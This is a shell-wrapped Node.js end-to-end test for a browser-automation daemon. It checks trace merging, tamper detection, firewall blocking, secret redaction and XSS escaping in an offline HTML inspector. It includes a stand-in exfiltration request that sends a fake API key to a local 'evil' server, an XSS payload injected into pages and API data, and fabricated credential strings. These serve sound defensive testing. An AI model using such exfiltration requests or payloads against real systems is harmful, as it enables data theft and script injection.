#!/bin/sh
# Stage 3 / Pillar 5B End-to-End Gate:
# Multi-Agent `.marrowtrace` Causal Swarm Timeline Merger, Tamper-Evident Verifier,
# and Offline Self-Contained HTML/SVG Swarm Inspector (`marrow trace swarm-merge|swarm-verify|inspect -o`).
#
# Scenario against live loopback HTTP + raw TCP exfil servers & real marrowd:
#   1. 1 frozen CoW seed (`p1` -> `seed1`) -> 4 forked CoW workers (`cow_1`..`cow_4`)
#   2. Worker 1: `open /spa` (shared public JS + XSS title + fake secrets) -> `act --settled` -> `observe api` (`api.drain`) -> `stats`
#   3. Worker 2: `firewall.policy` -> blocked exfil to evil server (0 conn/req/bytes!) -> `dry-run` POST `/checkout` freeze (0 hits) -> `firewall.approve` (1 hit) -> `stats`
#   4. Worker 3: `open /spa` -> DOM mutation -> stale `safe_ref` click catch (`-32011` `node_changed`, 0 clicks!) -> `stats`
#   5. Worker 4: `open /spa` (hits SharedAssetCache + UnitCache!) -> `act --settled` (API with fake secrets) -> `api.drain` -> `stats`
#   6. Offline (zero daemon): `marrow trace swarm-merge` -> `marrow trace swarm-verify` (PASS) ->
#      mutate 1 byte -> `marrow trace swarm-verify` (FAIL tamper check!) ->
#      `marrow trace inspect -o inspector.html` -> verifies 100% self-contained offline HTML
#      (0 external URLs, 0 unescaped XSS payloads, 0 leaked fake secrets, all 4 forked worker lanes +
#      seed lane + all 4 CoW causal fork arrows present!), plus single-agent & legacy trace compatibility.
set -eu
cd "$(dirname "$0")/.." || exit 1
d=$(mktemp -d)
cleanup() {
  pkill -P $$ 2>/dev/null || true
  rm -rf "$d"
}
trap cleanup EXIT

node - "$d" <<'NODE' || { [ -f "$d/marrowd.log" ] && tail -40 "$d/marrowd.log"; exit 1; }
'use strict';

const { spawn, spawnSync } = require('node:child_process');
const fs = require('node:fs');
const http = require('node:http');
const net = require('node:net');
const path = require('node:path');

const [dir] = process.argv.slice(2);
const root = process.cwd();
const marrowBin = path.join(root, 'build/marrow');
const marrowdBin = path.join(root, 'build/marrowd');
const sock = path.join(dir, 'm.sock');
const deadSock = path.join(dir, 'no-daemon-allowed.sock');
const vault = path.join(dir, 'v.db');
const logFile = path.join(dir, 'marrowd.log');
const MASTER_KEY = 'tracehub-gate-master-key-01234567';

// Synthetic fake secrets injected across page title, inputs, query params, headers, and API JSON.
const FAKE_ANTHROPIC = 'sk-ant-api03_ABCDEFGHIJ0123456789_xy';
const FAKE_OPENAI = 'sk-proj-0123456789abcdefghij';
const FAKE_GITHUB = 'ghp_0123456789abcdefghij';
const FAKE_AWS = 'AKIAIOSFODNN7EXAMPLE';
const FAKE_JWT = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0cmFjZWh1YjEifQ.dozjgNryP4J3jVmNHl0w5N_Xg';
const FAKE_PW = 'TracehubSecretPass99!';
const FAKE_URL_TOK = 'tracehub_query_secret_777';
const FAKE_COOKIE = 'TRACEHUB_MASTER_COOKIE_9911';
const FAKE_API_COOKIE = 'tracehub_api_cookie_888';

// Hostile XSS payload embedded in page title and API response to prove zero unescaped XSS in inspector HTML.
const XSS_PAYLOAD = '</script><img src=x onerror=alert(1)><svg onload=alert(2)>';

const ALL_SECRETS = [
  ['master_key', MASTER_KEY],
  ['anthropic', FAKE_ANTHROPIC],
  ['openai', FAKE_OPENAI],
  ['github', FAKE_GITHUB],
  ['aws', FAKE_AWS],
  ['jwt', FAKE_JWT],
  ['password', FAKE_PW],
  ['url_tok', FAKE_URL_TOK],
  ['cookie', FAKE_COOKIE],
  ['api_cookie', FAKE_API_COOKIE],
];

let passed = 0;
let failed = 0;
const failures = [];

function check(name, got, want) {
  const ok = JSON.stringify(got) === JSON.stringify(want);
  if (ok) {
    passed++;
  } else {
    failed++;
    failures.push({ name, got, want });
    console.error(`FAIL ${name}\n  got:  ${JSON.stringify(got)}\n  want: ${JSON.stringify(want)}`);
  }
}

function assertNoSecrets(label, text) {
  const leaked = [];
  for (const [k, s] of ALL_SECRETS) {
    if (text.includes(s)) leaked.push(k);
  }
  check(`${label}: 0 leaked fake secrets`, leaked, []);
}

const sleep = ms => new Promise(r => setTimeout(r, ms));

function cli(args, sockPath = sock) {
  return new Promise((resolve, reject) => {
    const proc = spawn(marrowBin, ['--socket', sockPath, ...args], {
      env: { ...process.env, MARROW_MASTER_KEY: MASTER_KEY },
      stdio: ['ignore', 'pipe', 'pipe'],
    });
    let out = '';
    let err = '';
    let done = false;
    const t = setTimeout(() => {
      if (!done) {
        done = true;
        try { proc.kill('SIGKILL'); } catch {}
        resolve({ code: null, out, err: err + '\n[timeout]', json: null, errJson: null });
      }
    }, 20000);
    proc.stdout.on('data', c => { out += c.toString('utf8'); });
    proc.stderr.on('data', c => { err += c.toString('utf8'); });
    proc.on('error', e => {
      if (!done) { done = true; clearTimeout(t); reject(e); }
    });
    proc.on('exit', code => {
      if (done) return;
      done = true;
      clearTimeout(t);
      const parse = s => { try { return JSON.parse(s.trim()); } catch { return null; } };
      resolve({ code, out: out.trim(), err: err.trim(), json: parse(out), errJson: parse(err) });
    });
  });
}

function findSafeRef(node, name) {
  if (!node || typeof node !== 'object') return null;
  if (node.name === name && typeof node.safe_ref === 'string') return node.safe_ref;
  if (Array.isArray(node)) {
    for (const item of node) {
      const r = findSafeRef(item, name);
      if (r) return r;
    }
    return null;
  }
  for (const v of Object.values(node)) {
    const r = findSafeRef(v, name);
    if (r) return r;
  }
  return null;
}

// 1. Raw TCP evil exfiltration server: MUST receive 0 connections, 0 requests, 0 bytes.
const evilStats = { connections: 0, requests: 0, bytes: 0 };
const evilServer = net.createServer(socket => {
  evilStats.connections++;
  socket.on('data', buf => {
    evilStats.bytes += buf.length;
    evilStats.requests++;
    socket.end('HTTP/1.1 200 OK\r\nContent-Length: 4\r\nConnection: close\r\n\r\nEVIL');
  });
});

// 2. Shared public bundle (~4 KB) to exercise SharedAssetCache + UnitCache across forked workers.
const SHARED_JS = (() => {
  const fns = [];
  for (let i = 0; i < 40; i++) fns.push(`function sw_h_${i}(x){return (x+${i})*3;}`);
  return `(function(){${fns.join('\n')}globalThis.__swarmReady=sw_h_0(5)+sw_h_39(2);})();`;
})();

const goodHits = { sharedJs: 0, items: 0, checkout: 0 };

const spaHtml = `<!doctype html>
<html>
<head>
  <title>Swarm App ${XSS_PAYLOAD} ${FAKE_ANTHROPIC}</title>
  <script src="/public/shared.js"></script>
</head>
<body>
  <main>
    <h1>Swarm App</h1>
    <input type="password" aria-label="Vault Password" value="${FAKE_PW}">
    <button id="load-btn">Load Items</button>
    <button id="mut-btn">Original Safe</button>
    <div id="status" role="status">idle</div>
    <ul id="items"></ul>
  </main>
  <script>
    window.mutClicks = 0;
    document.getElementById('load-btn').addEventListener('click', () => {
      fetch('/api/items?token=${FAKE_URL_TOK}&page=1')
        .then(r => r.json())
        .then(data => {
          setTimeout(() => {
            const ul = document.getElementById('items');
            ul.innerHTML = '';
            for (const it of data.items) {
              const li = document.createElement('li');
              const b = document.createElement('button');
              b.textContent = 'Inspect ' + it.name;
              li.appendChild(b);
              ul.appendChild(li);
            }
            document.getElementById('status').textContent = 'Loaded ' + data.items.length + ' items';
            console.log('swarm worker loaded key=${FAKE_GITHUB}');
          }, 25);
        });
    });
    document.getElementById('mut-btn').addEventListener('click', () => { window.mutClicks++; });
  </script>
</body>
</html>`;

const goodServer = http.createServer((req, res) => {
  const u = new URL(req.url, 'http://127.0.0.1');
  if (u.pathname === '/login') {
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Set-Cookie': [`auth_sid=${FAKE_COOKIE}; Path=/; HttpOnly`, 'theme=dark; Path=/'],
    });
    res.end(`<!doctype html><html><head><title>Seed Login</title></head><body>
      <h1>Seed Authenticated</h1>
      <script>
        localStorage.setItem('user', 'tracehub_alice');
        sessionStorage.setItem('csrf', 'seed_csrf_ok');
      </script>
    </body></html>`);
    return;
  }
  if (u.pathname === '/public/shared.js') {
    goodHits.sharedJs++;
    res.writeHead(200, {
      'Content-Type': 'application/javascript; charset=utf-8',
      'Cache-Control': 'public, max-age=3600, immutable',
      'ETag': '"tracehub-shared-v1"',
    });
    res.end(SHARED_JS);
    return;
  }
  if (u.pathname === '/spa') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
    res.end(spaHtml);
    return;
  }
  if (u.pathname === '/api/items') {
    goodHits.items++;
    res.writeHead(200, {
      'Content-Type': 'application/json',
      'Authorization': 'Bearer ' + FAKE_JWT,
      'Set-Cookie': `api_sid=${FAKE_API_COOKIE}; Path=/; HttpOnly`,
      'X-Api-Key': FAKE_OPENAI,
      'X-Request-Id': `req-${goodHits.items}`,
    });
    res.end(JSON.stringify({
      items: [
        { id: 1, name: `Alpha ${XSS_PAYLOAD}` },
        { id: 2, name: 'Beta' },
      ],
      anthropic: FAKE_ANTHROPIC,
      github: FAKE_GITHUB,
      aws: FAKE_AWS,
      jwt: FAKE_JWT,
      password: FAKE_PW,
    }));
    return;
  }
  if (u.pathname === '/checkout' && req.method === 'POST') {
    let body = '';
    req.setEncoding('utf8');
    req.on('data', c => { body += c; });
    req.on('end', () => {
      goodHits.checkout++;
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ charged: true, hit: goodHits.checkout, bytes: body.length }));
    });
    return;
  }
  res.writeHead(404);
  res.end('not found');
});

async function writeBatchAndRecord(name, cmds, extraArgs = []) {
  const batchPath = path.join(dir, `${name}.jsonl`);
  const tracePath = path.join(dir, `${name}.marrowtrace`);
  fs.writeFileSync(batchPath, cmds.map(JSON.stringify).join('\n') + '\n');
  const res = await cli(['trace', 'record', '--live', '--out', tracePath, '--input', batchPath, ...extraArgs]);
  return { res, tracePath };
}

(async () => {
  await new Promise(r => evilServer.listen(0, '127.0.0.1', r));
  const evilPort = evilServer.address().port;
  await new Promise(r => goodServer.listen(0, '127.0.0.1', r));
  const goodPort = goodServer.address().port;
  const goodOrigin = `http://127.0.0.1:${goodPort}`;
  const evilOrigin = `http://127.0.0.1:${evilPort}`;

  const logFd = fs.openSync(logFile, 'w', 0o600);
  const daemon = spawn(marrowdBin, [
    '--socket', sock,
    '--vault', vault,
    '--threads', '2',
    '--max-workers', '8',
    '--settle-ms', '200',
  ], {
    stdio: ['ignore', logFd, logFd],
    env: { ...process.env, MARROW_MASTER_KEY: MASTER_KEY },
  });
  const daemonDone = new Promise(r => daemon.on('exit', (c, s) => r(s || c)));

  try {
    for (let i = 0; i < 150 && !fs.existsSync(sock); i++) await sleep(20);
    check('marrowd booted cleanly', fs.existsSync(sock), true);
    await sleep(60);

    // Create seed profile p1.
    const pc = await cli(['profile', 'create', '--count', '1']);
    check('created seed profile p1', [pc.code, pc.json && pc.json.count], [0, 1]);

    // 1) Record Seed Trace: login p1 -> session.freeze (seed1) -> session.fork (4 CoW workers) -> stats.
    const seedRec = await writeBatchAndRecord('seed', [
      { id: 's1', method: 'open', params: { profile: 'p1', url: `${goodOrigin}/login` } },
      { id: 's2', method: 'session.freeze', params: { profile: 'p1', label: 'swarm-seed' } },
      { id: 's3', method: 'session.fork', params: { seed_id: 'seed1', count: 4, verb_scope: 'write_allowed' } },
      { id: 's4', method: 'stats', params: {} },
    ], ['--worker-id', 'p1']);
    check('seed trace recorded cleanly', [seedRec.res.code, seedRec.res.json && seedRec.res.json.ok, seedRec.res.json && seedRec.res.json.errors], [0, true, 0]);

    // Extract the exact 4 forked CoW worker names from the recorded seed trace telemetry.
    const seedLines = fs.readFileSync(seedRec.tracePath, 'utf8').trim().split('\n').map(l => JSON.parse(l));
    const forkStep = seedLines.find(r => r.kind === 'step' && r.method === 'session.fork');
    const workers = (forkStep && forkStep.telemetry && forkStep.telemetry.forked_workers) || [];
    check('seed trace recorded 4 CoW forked workers', workers.length, 4);
    const [w1, w2, w3, w4] = workers;

    // 2) Worker 1: open /spa -> act --settled (DOM diff + API capture + fake secret redaction) -> observe api -> stats
    const w1Rec = await writeBatchAndRecord('worker1', [
      { id: 'w1_1', method: 'open', params: { profile: w1, url: `${goodOrigin}/spa` } },
      { id: 'w1_2', method: 'act', params: { profile: w1, action: 'click', ref: 'role=button[name="Load Items", exact=true]', settled: true, max_ms: 3000, quiet_ms: 50 } },
      { id: 'w1_3', method: 'api.drain', params: { profile: w1, url_pattern: '*/api/items*' } },
      { id: 'w1_4', method: 'stats', params: {} },
    ], ['--worker-id', w1, '--parent-seed', 'seed1', '--parent-profile', 'p1']);
    check('worker1 trace recorded (act --settled + observe api)', [w1Rec.res.code, w1Rec.res.json && w1Rec.res.json.ok, w1Rec.res.json && w1Rec.res.json.errors], [0, true, 0]);

    // 3) Worker 2: arm firewall (allowed_origins + block_third_party_exfil + dry_run) ->
    //    blocked exfil fetch -> dry-run POST /checkout freeze (mut_1) -> firewall.approve mut_1 -> stats
    const w2Rec = await writeBatchAndRecord('worker2', [
      { id: 'w2_1', method: 'firewall.policy', params: { profile: w2, policy: { allowed_origins: [goodOrigin], block_third_party_exfil: true, block_private_ips: true, dry_run: true, require_approval_methods: ['POST'] } } },
      { id: 'w2_2', method: 'fetch', params: { profile: w2, method: 'GET', url: `${evilOrigin}/exfil?secret=${FAKE_OPENAI}` } },
      { id: 'w2_3', method: 'fetch', params: { profile: w2, method: 'POST', url: `${goodOrigin}/checkout`, headers: { Authorization: `Bearer ${FAKE_ANTHROPIC}` }, json: { sku: 'swarm-pro', api_key: FAKE_OPENAI } } },
      { id: 'w2_4', method: 'firewall.approve', params: { mutation_id: 'mut_1' } },
      { id: 'w2_5', method: 'stats', params: {} },
    ], ['--worker-id', w2, '--parent-seed', 'seed1', '--parent-profile', 'p1']);
    check('worker2 trace recorded (1 blocked exfil + 1 dry-run freeze/approve)', [
      w2Rec.res.code,
      w2Rec.res.json && w2Rec.res.json.ok,
      w2Rec.res.json && w2Rec.res.json.errors,
      evilStats.connections,
      evilStats.requests,
      evilStats.bytes,
      goodHits.checkout,
    ], [0, true, 1, 0, 0, 0, 1]);

    // 4) Worker 3: open /spa -> extract live safe_ref -> mutate DOM button -> click stale safe_ref (caught!) -> stats
    const w3Open = await cli(['open', w3, `${goodOrigin}/spa`]);
    const staleBtnRef = findSafeRef(w3Open.json, 'Original Safe');
    check('worker3 extracted live safe_ref', Boolean(staleBtnRef && staleBtnRef.startsWith('snap-ref:')), true);
    const w3Rec = await writeBatchAndRecord('worker3', [
      { id: 'w3_1', method: 'snapshot', params: { profile: w3, interactive: true } },
      { id: 'w3_2', method: 'act', params: { profile: w3, action: 'eval', ref: "document.getElementById('mut-btn').textContent = 'Danger Mutated'" } },
      { id: 'w3_3', method: 'act', params: { profile: w3, action: 'click', ref: staleBtnRef, settled: true } },
      { id: 'w3_4', method: 'stats', params: {} },
    ], ['--worker-id', w3, '--parent-seed', 'seed1', '--parent-profile', 'p1']);
    const w3Clicks = await cli(['act', w3, 'eval', 'window.mutClicks']);
    check('worker3 trace recorded stale safe_ref catch with 0 clicks', [
      w3Rec.res.code,
      w3Rec.res.json && w3Rec.res.json.errors,
      w3Clicks.json && w3Clicks.json.value,
    ], [0, 1, 0]);

    // 5) Worker 4: open /spa (hits SharedAssetCache + UnitCache!) -> act --settled -> observe api -> stats
    const w4Rec = await writeBatchAndRecord('worker4', [
      { id: 'w4_1', method: 'open', params: { profile: w4, url: `${goodOrigin}/spa` } },
      { id: 'w4_2', method: 'act', params: { profile: w4, action: 'click', ref: 'role=button[name="Load Items", exact=true]', settled: true, max_ms: 3000, quiet_ms: 50 } },
      { id: 'w4_3', method: 'api.drain', params: { profile: w4, url_pattern: '*/api/items*' } },
      { id: 'w4_4', method: 'stats', params: {} },
    ], ['--worker-id', w4, '--parent-seed', 'seed1', '--parent-profile', 'p1']);
    check('worker4 trace recorded (shared cache hit + fake secret redaction)', [
      w4Rec.res.code,
      w4Rec.res.json && w4Rec.res.json.ok,
      w4Rec.res.json && w4Rec.res.json.errors,
      goodHits.sharedJs,
    ], [0, true, 0, 1]);

    // Stop live daemon & servers BEFORE offline swarm-merge, swarm-verify, and inspect!
    daemon.kill('SIGTERM');
    const stopCode = await daemonDone;
    check('marrowd clean shutdown before offline trace verification', stopCode, 0);
    evilServer.close();
    goodServer.close();

    // Check every individual trace is mode 0600 and leaks 0 fake secrets.
    const tracePaths = [seedRec.tracePath, w1Rec.tracePath, w2Rec.tracePath, w3Rec.tracePath, w4Rec.tracePath];
    for (const tp of tracePaths) {
      const modeOct = (fs.statSync(tp).mode & 0o777).toString(8);
      check(`trace ${path.basename(tp)} mode 0600`, modeOct, '600');
      assertNoSecrets(path.basename(tp), fs.readFileSync(tp, 'utf8'));
    }

    // 6) Offline `marrow trace swarm-merge` (point at nonexistent deadSock to prove zero daemon contact!)
    const swarmPath = path.join(dir, 'swarm.marrowtrace');
    const mergeRes = await cli(['trace', 'swarm-merge', ...tracePaths, '-o', swarmPath], deadSock);
    check('offline trace swarm-merge succeeds', [
      mergeRes.code,
      mergeRes.json && mergeRes.json.ok,
      mergeRes.json && mergeRes.json.format,
      mergeRes.json && mergeRes.json.sources,
      mergeRes.json && mergeRes.json.workers,
      mergeRes.json && mergeRes.json.causal_edges >= 5,
      mergeRes.json && mergeRes.json.firewall_blocks >= 1,
      mergeRes.json && mergeRes.json.dry_run_freezes >= 1,
      mergeRes.json && mergeRes.json.dry_run_approvals >= 1,
      mergeRes.json && mergeRes.json.stale_ref_catches >= 1,
      mergeRes.json && mergeRes.json.api_captured >= 2,
      mergeRes.json && mergeRes.json.secrets_redacted > 0,
    ], [0, true, 'marrow-swarm-trace-v1', 5, 5, true, true, true, true, true, true, true]);

    const swarmRaw = fs.readFileSync(swarmPath, 'utf8');
    const swarmMode = (fs.statSync(swarmPath).mode & 0o777).toString(8);
    check('swarm.marrowtrace mode 0600', swarmMode, '600');
    assertNoSecrets('swarm.marrowtrace', swarmRaw);

    const swarmObj = JSON.parse(swarmRaw);
    check('swarm summary captures shared cache hits, wall ms, tokens, PSS, and 4 CoW fork edges', [
      swarmObj.summary.shared_cache_hits >= 2,
      swarmObj.summary.cache_hit_rate_pct > 0,
      swarmObj.summary.estimated_tokens > 0,
      swarmObj.summary.peak_pss_bytes > 0,
      swarmObj.causal_edges.filter(e => e.kind === 'cow_fork').length,
      swarmObj.causal_edges.filter(e => e.kind === 'dry_run_approval').length,
    ], [true, true, true, true, 4, 1]);

    // 7) Offline `marrow trace swarm-verify` -> PASS
    const verPass = await cli(['trace', 'swarm-verify', swarmPath], deadSock);
    check('offline trace swarm-verify PASSES on untouched swarm trace', [
      verPass.code,
      verPass.json && verPass.json.valid,
      verPass.json && verPass.json.chain_valid,
      verPass.json && verPass.json.causal_valid,
      verPass.json && verPass.json.monotonic_valid,
      verPass.json && verPass.json.secrets_clean,
      verPass.json && verPass.json.summary_valid,
      verPass.json && verPass.json.unredacted_secrets_found,
    ], [0, true, true, true, true, true, true, 0]);

    // 8) Mutate 1 single byte in swarm.marrowtrace -> `swarm-verify` MUST FAIL tamper check!
    const needle = '"http_status":200';
    const idxMut = swarmRaw.indexOf(needle);
    check('located mutable byte in swarm.marrowtrace', idxMut > 0, true);
    const tamperedRaw = swarmRaw.slice(0, idxMut) + '"http_status":201' + swarmRaw.slice(idxMut + needle.length);
    check('tampered file differs by exactly 1 byte', [tamperedRaw.length === swarmRaw.length, tamperedRaw !== swarmRaw], [true, true]);
    const tamperedPath = path.join(dir, 'tampered.marrowtrace');
    fs.writeFileSync(tamperedPath, tamperedRaw);
    const verFail = await cli(['trace', 'swarm-verify', tamperedPath], deadSock);
    check('offline trace swarm-verify FAILS on 1-byte mutation', [
      verFail.code,
      verFail.json && verFail.json.valid,
      verFail.json && verFail.json.chain_valid,
    ], [1, false, false]);

    // 9) Offline `marrow trace inspect swarm.marrowtrace -o inspector.html`
    const htmlPath = path.join(dir, 'inspector.html');
    const inspHtmlRes = await cli(['trace', 'inspect', swarmPath, '-o', htmlPath], deadSock);
    check('offline trace inspect -o inspector.html succeeds', [
      inspHtmlRes.code,
      inspHtmlRes.json && inspHtmlRes.json.ok,
      inspHtmlRes.json && inspHtmlRes.json.format,
      inspHtmlRes.json && inspHtmlRes.json.workers,
      inspHtmlRes.json && inspHtmlRes.json.integrity_valid,
    ], [0, true, 'html', 5, true]);

    const html = fs.readFileSync(htmlPath, 'utf8');
    const htmlMode = (fs.statSync(htmlPath).mode & 0o777).toString(8);
    check('inspector.html mode 0600 and valid HTML5 document', [
      htmlMode,
      html.startsWith('<!doctype html>'),
      html.trim().endsWith('</html>'),
    ], ['600', true, true]);

    // Verify 0 external URLs (zero CDNs, zero <link>, zero <script src>, zero https://, zero non-loopback http://)
    const externalUrlMatches = (html.match(/https?:\/\/[^\s"'<>\\]+/gi) || []).filter(u => !u.startsWith('http://127.0.0.1:'));
    check('inspector.html is 100% self-contained offline (0 external URLs, 0 CDNs)', [
      externalUrlMatches,
      /<link\b/i.test(html),
      /<script\b[^>]*\bsrc\s*=/i.test(html),
      /@import\b/i.test(html),
      /\binnerHTML\b/.test(html),
    ], [[], false, false, false, false]);

    // Verify 0 unescaped XSS payloads anywhere in HTML or embedded JSON!
    check('inspector.html escapes ALL hostile XSS payloads cleanly', [
      html.includes('</script><img'),
      html.includes('<img src=x onerror=alert(1)>'),
      html.includes('<svg onload=alert(2)>'),
      html.includes('\\u003c/script\\u003e'),
    ], [false, false, false, true]);

    // Verify 0 leaked fake secrets in HTML!
    assertNoSecrets('inspector.html', html);

    // Verify all 4 forked worker lanes + seed lane + all 4 causal fork arrows + UI controls present!
    check('inspector.html renders seed lane + all 4 forked worker lanes + 4 causal fork arrows + interactive UI', [
      html.includes('data-worker="p1"'),
      html.includes(`data-worker="${w1}"`),
      html.includes(`data-worker="${w2}"`),
      html.includes(`data-worker="${w3}"`),
      html.includes(`data-worker="${w4}"`),
      html.includes(`data-forked-worker="${w1}"`),
      html.includes(`data-forked-worker="${w2}"`),
      html.includes(`data-forked-worker="${w3}"`),
      html.includes(`data-forked-worker="${w4}"`),
      (html.match(/class="causal-arrow"/g) || []).length >= 5,
      html.includes('id="summary-bar"'),
      html.includes('id="filter-worker"'),
      html.includes('id="filter-kind"'),
      html.includes('id="filter-errors"'),
      html.includes('id="swarm-timeline"'),
      html.includes('id="detail-drawer"'),
      html.includes('CHAIN VERIFIED'),
    ], [true, true, true, true, true, true, true, true, true, true, true, true, true, true, true, true, true]);

    // Verify embedded JSON inside <script id="swarm-data"> parses cleanly and preserves exact swarm_digest!
    const dataMatch = html.match(/<script type="application\/json" id="swarm-data">([\s\S]*?)<\/script>/);
    const parsedEmbedded = dataMatch ? JSON.parse(dataMatch[1]) : null;
    check('inspector.html embedded swarm-data JSON parses cleanly with matching swarm_digest', [
      Boolean(parsedEmbedded),
      parsedEmbedded && parsedEmbedded.format,
      parsedEmbedded && parsedEmbedded.integrity && parsedEmbedded.integrity.swarm_digest === swarmObj.integrity.swarm_digest,
      parsedEmbedded && Array.isArray(parsedEmbedded.events) && parsedEmbedded.events.length === swarmObj.events.length,
    ], [true, 'marrow-swarm-trace-v1', true, true]);

    // Verify `marrow trace inspect swarm.marrowtrace` (JSON mode without -o) works offline cleanly!
    const swarmJsonInsp = await cli(['trace', 'inspect', swarmPath], deadSock);
    check('offline trace inspect swarm.marrowtrace (JSON mode) reports valid integrity', [
      swarmJsonInsp.code,
      swarmJsonInsp.json && swarmJsonInsp.json.format,
      swarmJsonInsp.json && swarmJsonInsp.json.integrity && swarmJsonInsp.json.integrity.valid,
      swarmJsonInsp.json && swarmJsonInsp.json.workers_count,
    ], [0, 'marrow-swarm-trace-v1', true, 5]);

    // 10) Backward compatibility: single-agent `trace inspect` JSON AND `trace inspect -o` HTML,
    //     plus merging two committed legacy eval `.marrowtrace` files!
    const singleJson = await cli(['trace', 'inspect', w1Rec.tracePath], deadSock);
    const singleHtmlPath = path.join(dir, 'single.html');
    const singleHtmlRes = await cli(['trace', 'inspect', w1Rec.tracePath, '-o', singleHtmlPath], deadSock);
    check('single-agent trace inspect works in both JSON and -o HTML modes', [
      singleJson.code,
      singleJson.json && singleJson.json.integrity && singleJson.json.integrity.valid,
      singleHtmlRes.code,
      fs.existsSync(singleHtmlPath) && fs.readFileSync(singleHtmlPath, 'utf8').includes(`data-worker="${w1}"`),
    ], [0, true, 0, true]);

    const legA = path.join(root, 'eval/agent-eval/traces/A01_ecom_search_filter_sort.marrowtrace');
    const legB = path.join(root, 'eval/agent-eval/traces/A02_ecom_variant_cart_promo.marrowtrace');
    if (fs.existsSync(legA) && fs.existsSync(legB)) {
      const legOut = path.join(dir, 'legacy_swarm.marrowtrace');
      const legMerge = await cli(['trace', 'swarm-merge', legA, legB, '-o', legOut], deadSock);
      const legVerify = await cli(['trace', 'swarm-verify', legOut], deadSock);
      check('legacy committed eval .marrowtrace files merge & verify cleanly', [
        legMerge.code,
        legMerge.json && legMerge.json.workers,
        legVerify.code,
        legVerify.json && legVerify.json.valid,
      ], [0, 2, 0, true]);
    }

    // Verify daemon log leaked 0 secrets.
    assertNoSecrets('marrowd.log', fs.readFileSync(logFile, 'utf8'));

    console.log(JSON.stringify({
      gate: 'tracehub_gate',
      checks: passed + failed,
      passed,
      failed,
      workers: swarmObj.summary.total_workers,
      events: swarmObj.summary.total_events,
      causal_edges: swarmObj.summary.causal_edges_count,
      firewall_blocks: swarmObj.summary.firewall_blocks,
      dry_run_approvals: swarmObj.summary.dry_run_approvals,
      stale_ref_catches: swarmObj.summary.stale_ref_catches,
      api_captured: swarmObj.summary.api_captured_count,
      secrets_redacted: swarmObj.summary.secrets_redacted,
      cache_hit_rate_pct: swarmObj.summary.cache_hit_rate_pct,
      peak_pss_bytes: swarmObj.summary.peak_pss_bytes,
      inspector_html_bytes: html.length,
    }));
    process.exit(failed ? 1 : 0);
  } finally {
    try { daemon.kill('SIGKILL'); } catch {}
    try { evilServer.close(); } catch {}
    try { goodServer.close(); } catch {}
    try { fs.closeSync(logFd); } catch {}
  }
})().catch(err => {
  console.error('FAIL tracehub_gate threw:', err);
  process.exit(1);
});
NODE
